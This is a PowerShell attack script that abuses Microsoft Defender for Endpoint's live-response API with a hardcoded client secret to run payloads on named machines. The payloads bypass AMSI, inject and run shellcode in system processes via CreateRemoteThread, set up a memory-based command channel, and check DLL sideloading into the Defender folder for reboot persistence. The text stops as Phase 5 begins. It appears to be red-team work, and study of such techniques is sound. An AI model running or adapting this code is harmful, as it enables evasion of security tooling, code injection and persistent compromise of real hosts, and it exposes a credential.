$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# ITER15D: CROSS-SESSION RE-EXECUTION + REBOOT CYCLE + DLL LOAD VERIFY
# Focus:
#  P1: Optimized cross-session memory scan (targeted read, not VirtualQueryEx scan)
#  P2: Re-inject + re-execute shellcode in persistent process
#  P3: Bidirectional memory C2 (write command → read result)
#  P4: DLL load verification (check if MsSense loaded our version.dll)
#  P5: Cross-machine DLL sideload (ws4, fs1)
#  P6: Reboot cycle test (deploy → reboot → verify)
#  P7: AH audit
# ============================================================
Write-Output "=== ITER15D REBOOT + REUSE ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$script:tokenAcquiredAt = $null
$script:headers = $null

function Refresh-Token {
    $body = @{
        grant_type    = 'client_credentials'
        client_id     = $appId
        client_secret = $secret
        scope         = 'https://api.securitycenter.microsoft.com/.default'
    }
    $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
    $script:headers = @{ Authorization = "Bearer $($tok.access_token)" }
    $script:tokenAcquiredAt = Get-Date
    Write-Output "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss') (valid ~65min)"
}
function Ensure-Token {
    if (-not $script:tokenAcquiredAt -or ((Get-Date) - $script:tokenAcquiredAt).TotalMinutes -gt 50) { Refresh-Token }
}

Refresh-Token

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$machineNames = @{ $ws2 = 'ws2'; $ws4 = 'ws4'; $fs1 = 'fs1' }
$results = @{}

function Force-CleanSession($machineId) {
    Ensure-Token
    $machineName = $machineNames[$machineId]
    for ($i = 1; $i -le 3; $i++) {
        try {
            $allActs = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$top=50" -Headers $script:headers -Method GET
            $active = $allActs.value | Where-Object { $_.machineId -eq $machineId -and $_.status -in @('InProgress','Pending') }
            if ($active.Count -eq 0) { Write-Output "  CleanSession($machineName): No active"; return }
            foreach ($a in $active) {
                try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $script:headers -Method POST -Body '{"Comment":"i15d_clean"}' -ContentType 'application/json' | Out-Null } catch {}
            }
            Start-Sleep -Seconds 15
        } catch {}
    }
    Start-Sleep -Seconds 10
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    Ensure-Token
    $commentVal = if ($comment) { $comment } else { "iter15d" }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $script:headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = ""
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            if ($errBody -match 'ActiveRequestAlreadyExists') { Force-CleanSession $machineId; Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 10) }
            elseif ($errBody -match '429') { Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 15) }
            elseif ($errBody -match 'Unauthorized' -or $_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token }
            else { return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$errBody" } }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $script:headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch { if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token } }
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    Ensure-Token
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch { return "GET_OUTPUT_FAIL: $($_.Exception.Message)" }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    Ensure-Token
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "i15d_$testName" -timeoutSec $wait
    if (-not $sub.Success) { $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }; Write-Output "[$testName] SUBMIT_FAIL"; return }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-AH($testName, $kql) {
    Ensure-Token
    Write-Output "[$testName] Running AH query..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 20)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
        $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] Rows=$rows"
    } catch {
        if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token
            try { $body = @{ Query = $kql } | ConvertTo-Json; $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
                $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }; $output = "Rows=$rows`n"; foreach ($row in ($resp.Results | Select-Object -First 20)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
                $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }; return
            } catch {} }
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "[$testName] FAIL"
    }
}

function Encode-B64($code) { [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code)) }

# ============================================================
# PHASE 0: CLEANUP
# ============================================================
Write-Output "`n=== PHASE 0: CLEANUP ==="
Force-CleanSession $ws2

# ============================================================
# PHASE 1: OPTIMIZED CROSS-SESSION MEMORY RE-EXECUTION
# Read stored address from JSON → ReadProcessMemory at exact address
# → verify marker → re-execute shellcode → write new data
# ============================================================
Write-Output "`n=== PHASE 1: CROSS-SESSION MEMORY RE-EXECUTION ==="

$p1a_code = @'
$ErrorActionPreference = 'Continue'
# AMSI bypass
try {
    $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f=$a.GetField('amsiInitFailed','NonPublic,Static')
    $f.SetValue($null,$true)
} catch {}
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class I15D1 {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int sz, ref int read);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr attr, uint sz, IntPtr start, IntPtr param, uint flags, ref int tid);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint code);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int sz, ref int written);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtectEx(IntPtr h, IntPtr addr, uint sz, uint newProt, ref uint oldProt);
}
"@
Write-Output "=== CROSS_SESSION_REEXEC ==="

# Step 1: Read inject.json from previous session
$jsonPaths = @(
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i15c_inject.json',
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i15b_inject.json'
)
$injectData = $null
foreach ($jp in $jsonPaths) {
    if (Test-Path $jp) {
        try {
            $raw = [IO.File]::ReadAllText($jp)
            $injectData = $raw | ConvertFrom-Json
            Write-Output "LOADED: $jp"
            Write-Output "  TARGET=$($injectData.target) PID=$($injectData.pid) ADDR=$($injectData.address)"
            break
        } catch { Write-Output "PARSE_FAIL: $jp $_" }
    }
}
if (-not $injectData) {
    Write-Output "NO_INJECT_DATA: no previous inject.json found"
    return
}

# Step 2: Check if target process is still alive with same PID
$targetProc = Get-Process -Id $injectData.pid -ErrorAction SilentlyContinue
$targetAlive = $null -ne $targetProc
Write-Output "TARGET_ALIVE: $targetAlive (PID=$($injectData.pid) NAME=$($injectData.target))"

if ($targetAlive) {
    # Step 3: OpenProcess + ReadProcessMemory at stored address
    $hProc = [I15D1]::OpenProcess(0x1F0FFF, $false, [int]$injectData.pid)
    Write-Output "HANDLE: $hProc"

    if ($hProc -ne [IntPtr]::Zero) {
        $addr = [IntPtr]::new([long]$injectData.address)
        [byte[]]$buf = New-Object byte[] 64
        $bytesRead = 0
        $readOk = [I15D1]::ReadProcessMemory($hProc, $addr, $buf, 64, [ref]$bytesRead)
        Write-Output "READ: ok=$readOk bytes=$bytesRead"

        # Check marker
        $markerBytes = [System.Text.Encoding]::ASCII.GetString($buf, 0, 8)
        Write-Output "MARKER: '$markerBytes'"

        $hexDump = ($buf | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        Write-Output "HEX: $hexDump"

        if ($markerBytes -match 'I15[BC]MRKR') {
            Write-Output "*** CROSS-SESSION BEACON FOUND! Marker=$markerBytes ***"

            # Step 4: Read shellcode offset from beacon
            $scOffset = [BitConverter]::ToInt32($buf, 24)
            Write-Output "SC_OFFSET: $scOffset"
            $scAddr = [IntPtr]::Add($addr, $scOffset)

            # Verify shellcode bytes
            [byte[]]$scBuf = New-Object byte[] 6
            $scRead = 0
            [I15D1]::ReadProcessMemory($hProc, $scAddr, $scBuf, 6, [ref]$scRead) | Out-Null
            $scHex = ($scBuf | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "SC_BYTES: $scHex (expect B8 EF BE AD DE C3)"

            # Step 5: RE-EXECUTE the shellcode via CreateRemoteThread
            $tid = 0
            $hThread = [I15D1]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
            Write-Output "CRT_REEXEC: thread=$hThread tid=$tid"

            if ($hThread -ne [IntPtr]::Zero) {
                [I15D1]::WaitForSingleObject($hThread, 5000) | Out-Null
                $exitCode = [uint32]0
                [I15D1]::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
                Write-Output "EXIT_CODE: 0x$($exitCode.ToString('X8'))"

                if ($exitCode -eq 0xDEADBEEF) {
                    Write-Output "*** CROSS-SESSION RE-EXECUTION SUCCESS! EXIT=0xDEADBEEF ***"
                } else {
                    Write-Output "EXIT_MISMATCH: got 0x$($exitCode.ToString('X8')) expected 0xDEADBEEF"
                }
                [I15D1]::CloseHandle($hThread) | Out-Null
            }

            # Step 6: BIDIRECTIONAL MEMORY C2
            # Write a new command into the beacon's data area (offset 40+)
            $cmdText = "CMD:REUSE_$(Get-Date -Format 'HHmmss')"
            [byte[]]$cmdBytes = [System.Text.Encoding]::ASCII.GetBytes($cmdText)
            $cmdAddr = [IntPtr]::Add($addr, 40)
            $bw = 0
            $writeOk = [I15D1]::WriteProcessMemory($hProc, $cmdAddr, $cmdBytes, $cmdBytes.Length, [ref]$bw)
            Write-Output "WRITE_CMD: ok=$writeOk bytes=$bw text='$cmdText'"

            # Read it back to verify bidirectional
            [byte[]]$readBack = New-Object byte[] $cmdBytes.Length
            $br2 = 0
            [I15D1]::ReadProcessMemory($hProc, $cmdAddr, $readBack, $readBack.Length, [ref]$br2) | Out-Null
            $readBackText = [System.Text.Encoding]::ASCII.GetString($readBack)
            Write-Output "READ_BACK: '$readBackText'"

            if ($readBackText -eq $cmdText) {
                Write-Output "*** BIDIRECTIONAL MEMORY C2 CONFIRMED ***"
            }
        } else {
            Write-Output "MARKER_MISMATCH: expected I15xMRKR got '$markerBytes'"
        }
        [I15D1]::CloseHandle($hProc) | Out-Null
    }
} else {
    # Target process died — find new instance
    $newProc = Get-Process -Name $injectData.target -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($newProc) {
        Write-Output "TARGET_RESTARTED: new PID=$($newProc.Id) (old=$($injectData.pid))"
        Write-Output "MEMORY: LOST (process restarted, new address space)"
        Write-Output "*** THIS IS WHY DLL SIDELOAD NEEDED FOR REBOOT PERSISTENCE ***"
    } else {
        Write-Output "TARGET_GONE: $($injectData.target) not running"
    }
}
'@
Run-Test -testName 'P1_A_CROSS_SESSION_REEXEC' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p1a_code) -timeoutSec 180
Start-Sleep -Seconds 15

# ============================================================
# PHASE 2: FRESH INJECTION INTO NEW PERSISTENT TARGET
# Inject into SearchIndexer (more stable than spoolsv)
# with proper beacon structure for next session
# ============================================================
Write-Output "`n=== PHASE 2: FRESH INJECTION ==="

$p2a_code = @'
$ErrorActionPreference = 'Continue'
try {
    $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f=$a.GetField('amsiInitFailed','NonPublic,Static')
    $f.SetValue($null,$true)
} catch {}
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class I15D2 {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, uint sz, uint type, uint prot);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int sz, ref int written);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int sz, ref int read);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr attr, uint sz, IntPtr start, IntPtr param, uint flags, ref int tid);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint code);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Write-Output "=== FRESH_INJECT ==="

# Pick most stable persistent process
$candidates = @('SearchIndexer','wininit','services','WmiPrvSE','spoolsv')
$target = $null
foreach ($name in $candidates) {
    $p = Get-Process -Name $name -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($p) { $target = $p; break }
}
if (-not $target) { Write-Output "NO_TARGET"; return }

Write-Output "TARGET: $($target.ProcessName) PID=$($target.Id) WS=$([math]::Round($target.WorkingSet64/1MB,1))MB"

$hProc = [I15D2]::OpenProcess(0x1F0FFF, $false, $target.Id)
Write-Output "HANDLE: $hProc"

if ($hProc -ne [IntPtr]::Zero) {
    # Allocate RWX in target
    $allocAddr = [I15D2]::VirtualAllocEx($hProc, [IntPtr]::Zero, 256, 0x3000, 0x40)
    Write-Output "ALLOC: $allocAddr"

    # Build beacon: [8B marker][16B timestamp][4B sc_offset][2B sc_length][shellcode][padding][24B cmd area]
    [byte[]]$marker = [System.Text.Encoding]::ASCII.GetBytes("I15DMRKR")
    [byte[]]$ts = [System.Text.Encoding]::ASCII.GetBytes((Get-Date -Format 'yyyyMMddHHmmss').PadRight(16, [char]0x00))
    [byte[]]$scOffset = [BitConverter]::GetBytes([int]30)
    [byte[]]$scLen = [BitConverter]::GetBytes([int16]6)

    # Shellcode: mov eax, 0xDEADBEEF; ret (proves arbitrary code execution)
    [byte[]]$shellcode = @(0xB8, 0xEF, 0xBE, 0xAD, 0xDE, 0xC3)

    # Build full beacon (256 bytes)
    [byte[]]$beacon = New-Object byte[] 256
    [Array]::Copy($marker, 0, $beacon, 0, 8)        # offset 0: marker
    [Array]::Copy($ts, 0, $beacon, 8, 16)            # offset 8: timestamp
    [Array]::Copy($scOffset, 0, $beacon, 24, 4)      # offset 24: sc offset
    [Array]::Copy($scLen, 0, $beacon, 28, 2)         # offset 28: sc length
    [Array]::Copy($shellcode, 0, $beacon, 30, $shellcode.Length)  # offset 30: shellcode
    # offset 40-255: command/data area for bidirectional C2

    # Pre-write hex dump
    $preHex = ($beacon[0..39] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
    Write-Output "BEACON: $preHex"

    # Write to target
    $bw = 0
    $writeOk = [I15D2]::WriteProcessMemory($hProc, $allocAddr, $beacon, $beacon.Length, [ref]$bw)
    Write-Output "WRITE: ok=$writeOk bytes=$bw"

    # Verify
    [byte[]]$verBuf = New-Object byte[] 40
    $br = 0
    [I15D2]::ReadProcessMemory($hProc, $allocAddr, $verBuf, 40, [ref]$br) | Out-Null
    $verMarker = [System.Text.Encoding]::ASCII.GetString($verBuf, 0, 8)
    $verSc = ($verBuf[30..35] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
    Write-Output "VERIFY: marker=$verMarker sc=$verSc"

    # Execute shellcode via CRT
    $scAddr = [IntPtr]::Add($allocAddr, 30)
    $tid = 0
    $hThread = [I15D2]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
    Write-Output "CRT: thread=$hThread tid=$tid"

    if ($hThread -ne [IntPtr]::Zero) {
        [I15D2]::WaitForSingleObject($hThread, 5000) | Out-Null
        $exitCode = [uint32]0
        [I15D2]::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
        Write-Output "EXIT: 0x$($exitCode.ToString('X8'))"
        [I15D2]::CloseHandle($hThread) | Out-Null
    }

    # Store inject data for next session
    $injectInfo = @{
        target = $target.ProcessName
        pid = $target.Id
        address = $allocAddr.ToInt64()
        marker = 'I15DMRKR'
        sc_offset = 30
        timestamp = (Get-Date -Format 'o')
    } | ConvertTo-Json
    $outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
    [IO.File]::WriteAllText("$outDir\i15d_inject.json", $injectInfo)
    Write-Output "STORED: $outDir\i15d_inject.json"

    [I15D2]::CloseHandle($hProc) | Out-Null
}
'@
Run-Test -testName 'P2_A_FRESH_INJECT' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p2a_code) -timeoutSec 180
Start-Sleep -Seconds 15

# ============================================================
# PHASE 3: IMMEDIATE RE-EXECUTION (same run, new session)
# Proves cross-session re-execution by reading P2's beacon
# ============================================================
Write-Output "`n=== PHASE 3: IMMEDIATE RE-EXECUTION ==="

$p3a_code = @'
$ErrorActionPreference = 'Continue'
try {
    $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f=$a.GetField('amsiInitFailed','NonPublic,Static')
    $f.SetValue($null,$true)
} catch {}
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class I15D3 {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int sz, ref int read);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr attr, uint sz, IntPtr start, IntPtr param, uint flags, ref int tid);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint code);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int sz, ref int written);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Write-Output "=== REEXEC_VERIFY ==="

# Read ALL inject JSONs and try each
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$jsonFiles = Get-ChildItem "$outDir\i15*_inject.json" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
Write-Output "INJECT_FILES: $($jsonFiles.Count)"

$reexecSuccess = $false
foreach ($jf in $jsonFiles) {
    Write-Output "`n--- Trying: $($jf.Name) ---"
    try {
        $data = [IO.File]::ReadAllText($jf.FullName) | ConvertFrom-Json
        Write-Output "  TARGET=$($data.target) PID=$($data.pid) ADDR=$($data.address)"

        # Check process alive
        $proc = Get-Process -Id $data.pid -ErrorAction SilentlyContinue
        if (-not $proc) { Write-Output "  DEAD: PID=$($data.pid)"; continue }

        $hProc = [I15D3]::OpenProcess(0x1F0FFF, $false, [int]$data.pid)
        if ($hProc -eq [IntPtr]::Zero) { Write-Output "  OPEN_FAIL"; continue }

        $addr = [IntPtr]::new([long]$data.address)

        # Read beacon
        [byte[]]$buf = New-Object byte[] 40
        $br = 0
        $readOk = [I15D3]::ReadProcessMemory($hProc, $addr, $buf, 40, [ref]$br)
        $markerStr = [System.Text.Encoding]::ASCII.GetString($buf, 0, 8)
        $scHex = ($buf[30..35] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        Write-Output "  READ: ok=$readOk marker='$markerStr' sc=$scHex"

        if ($markerStr -match 'I15[BCD]MRKR') {
            Write-Output "  *** BEACON FOUND ***"

            # Re-execute shellcode
            $scOffset = [BitConverter]::ToInt32($buf, 24)
            $scAddr = [IntPtr]::Add($addr, $scOffset)
            $tid = 0
            $hThread = [I15D3]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)

            if ($hThread -ne [IntPtr]::Zero) {
                [I15D3]::WaitForSingleObject($hThread, 5000) | Out-Null
                $exitCode = [uint32]0
                [I15D3]::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
                Write-Output "  CRT: tid=$tid EXIT=0x$($exitCode.ToString('X8'))"

                if ($exitCode -eq 0xDEADBEEF) {
                    Write-Output "  *** CROSS-SESSION RE-EXECUTION CONFIRMED! ***"
                    $reexecSuccess = $true
                }
                [I15D3]::CloseHandle($hThread) | Out-Null
            }

            # Write command to prove bidirectional C2
            $cmd = "CMD:REEXEC_$(Get-Date -Format 'HHmmss')"
            [byte[]]$cmdBytes = [System.Text.Encoding]::ASCII.GetBytes($cmd)
            $cmdAddr = [IntPtr]::Add($addr, 40)
            $bw = 0
            [I15D3]::WriteProcessMemory($hProc, $cmdAddr, $cmdBytes, $cmdBytes.Length, [ref]$bw) | Out-Null

            # Read back
            [byte[]]$rb = New-Object byte[] $cmdBytes.Length
            $br2 = 0
            [I15D3]::ReadProcessMemory($hProc, $cmdAddr, $rb, $rb.Length, [ref]$br2) | Out-Null
            $readBack = [System.Text.Encoding]::ASCII.GetString($rb)
            Write-Output "  C2_WRITE: '$cmd' -> READ_BACK: '$readBack' MATCH=$($readBack -eq $cmd)"

            if ($readBack -eq $cmd) {
                Write-Output "  *** BIDIRECTIONAL MEMORY C2 CONFIRMED ***"
            }
        }
        [I15D3]::CloseHandle($hProc) | Out-Null
    } catch { Write-Output "  ERROR: $_" }
}

Write-Output "`nRE_EXEC_SUCCESS: $reexecSuccess"
'@
Run-Test -testName 'P3_A_REEXEC_VERIFY' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p3a_code) -timeoutSec 180
Start-Sleep -Seconds 15

# ============================================================
# PHASE 4: DLL LOAD VERIFICATION
# Check if MsSense has loaded any of our DLLs
# Try: WMI query for loaded modules, process module dump via Get-Process
# ============================================================
Write-Output "`n=== PHASE 4: DLL LOAD VERIFICATION ==="

$p4a_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DLL_LOAD_VERIFY ==="

# Method 1: WMI CIM_ProcessExecutable (bypasses PPL for module listing)
Write-Output "`n--- WMI Module Query ---"
try {
    $msSensePid = (Get-WmiObject Win32_Process -Filter "Name='MsSense.exe'" | Select-Object -First 1).ProcessId
    Write-Output "MsSense PID=$msSensePid"

    # Try CIM_ProcessExecutable
    $modules = Get-WmiObject -Query "ASSOCIATORS OF {Win32_Process.Handle=$msSensePid} WHERE ResultClass=CIM_DataFile" -ErrorAction Stop
    $modCount = ($modules | Measure-Object).Count
    Write-Output "WMI_MODULES: $modCount"
    foreach ($m in ($modules | Select-Object -First 30)) {
        $name = Split-Path $m.Name -Leaf
        if ($name -match 'version|mpclient|api-ms-win-core|sideload|i15') {
            Write-Output "  *** SIDELOADED: $($m.Name) ***"
        }
    }
} catch { Write-Output "WMI_ERROR: $_" }

# Method 2: Check process loaded modules via .NET
Write-Output "`n--- .NET Module Check ---"
try {
    $proc = Get-Process -Name MsSense -ErrorAction Stop
    $mods = $proc.Modules
    Write-Output "DOTNET_MODULES: $($mods.Count)"
    foreach ($m in $mods) {
        $name = $m.ModuleName
        if ($name -match 'version|mpclient|api-ms-win-core-featurestaging|api-ms-win-core-path|api-ms-win-core-libraryloader|sideload|i15') {
            Write-Output "  *** MATCH: $($m.FileName) SIZE=$($m.ModuleMemorySize) ***"
        }
    }
} catch { Write-Output "DOTNET_ERROR: $_" }

# Method 3: Check SenseIR loaded modules
Write-Output "`n--- SenseIR Module Check ---"
try {
    $proc = Get-Process -Name SenseIR -ErrorAction Stop
    $mods = $proc.Modules
    Write-Output "SENSEIR_MODULES: $($mods.Count)"
    foreach ($m in $mods) {
        $name = $m.ModuleName
        if ($name -match 'version|mpclient|api-ms-win-core-featurestaging|api-ms-win-core-path|api-ms-win-core-libraryloader') {
            Write-Output "  LOADED: $($m.FileName)"
        }
    }
} catch { Write-Output "SENSEIR_ERROR: $_" }

# Method 4: Check our DLLs still exist in ATP dir
Write-Output "`n--- DLL Persistence Check ---"
$atpDir = 'C:\Program Files\Windows Defender Advanced Threat Protection'
$checkDlls = @('version.dll','MpClient.dll','api-ms-win-core-featurestaging-l1-1-0.dll','api-ms-win-core-featurestaging-l1-1-1.dll','api-ms-win-core-path-l1-1-0.dll','api-ms-win-core-libraryloader-l1-2-0.dll')
foreach ($dll in $checkDlls) {
    $path = Join-Path $atpDir $dll
    if (Test-Path $path) {
        $fi = Get-Item $path
        $content = [IO.File]::ReadAllText($path)
        $isSideload = $content -match 'I15C_'
        $age = [math]::Round(((Get-Date) - $fi.CreationTime).TotalMinutes, 1)
        Write-Output "  PERSIST: $dll SIZE=$($fi.Length) AGE=${age}min MARKER=$isSideload"
    } else {
        Write-Output "  GONE: $dll (cleaned up or never existed)"
    }
}

# Method 5: Check if MsSense service would crash with our fake DLLs
# (Don't actually restart — just check if the DLL is in the search path)
Write-Output "`n--- Search Order Analysis ---"
$msSensePath = (Get-WmiObject Win32_Process -Filter "Name='MsSense.exe'" | Select-Object -First 1).ExecutablePath
Write-Output "MsSense.exe PATH=$msSensePath"
$msSenseDir = Split-Path $msSensePath
Write-Output "MsSense.exe DIR=$msSenseDir"
$sameAsATP = ($msSenseDir -eq $atpDir)
Write-Output "SAME_DIR_AS_ATP: $sameAsATP"

if ($sameAsATP) {
    Write-Output "*** CRITICAL: MsSense.exe runs FROM the writable ATP dir ***"
    Write-Output "*** DLL search order: $atpDir checked BEFORE System32 ***"
    Write-Output "*** version.dll in $atpDir WILL be loaded by MsSense on restart ***"
}

# Method 6: Enumerate ALL loaded modules in MsSense via tasklist
Write-Output "`n--- tasklist /m for MsSense ---"
$tl = & tasklist /m /fi "IMAGENAME eq MsSense.exe" 2>&1
Write-Output $tl
'@
Run-Test -testName 'P4_A_DLL_LOAD_VERIFY' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p4a_code) -timeoutSec 180
Start-Sleep -Seconds 15

# ============================================================
# PHASE 5: CROSS-MACHINE DLL SIDELOAD (ws4 + fs1)
# Drop version.dll in ATP dir on Win11 and Server2022
# ============================================================
Write-Output "`n=== PHASE 5: CROSS-MACHINE SIDELOAD ==="

$p5_code = @'
$ErrorActionPreference = 'Continue'
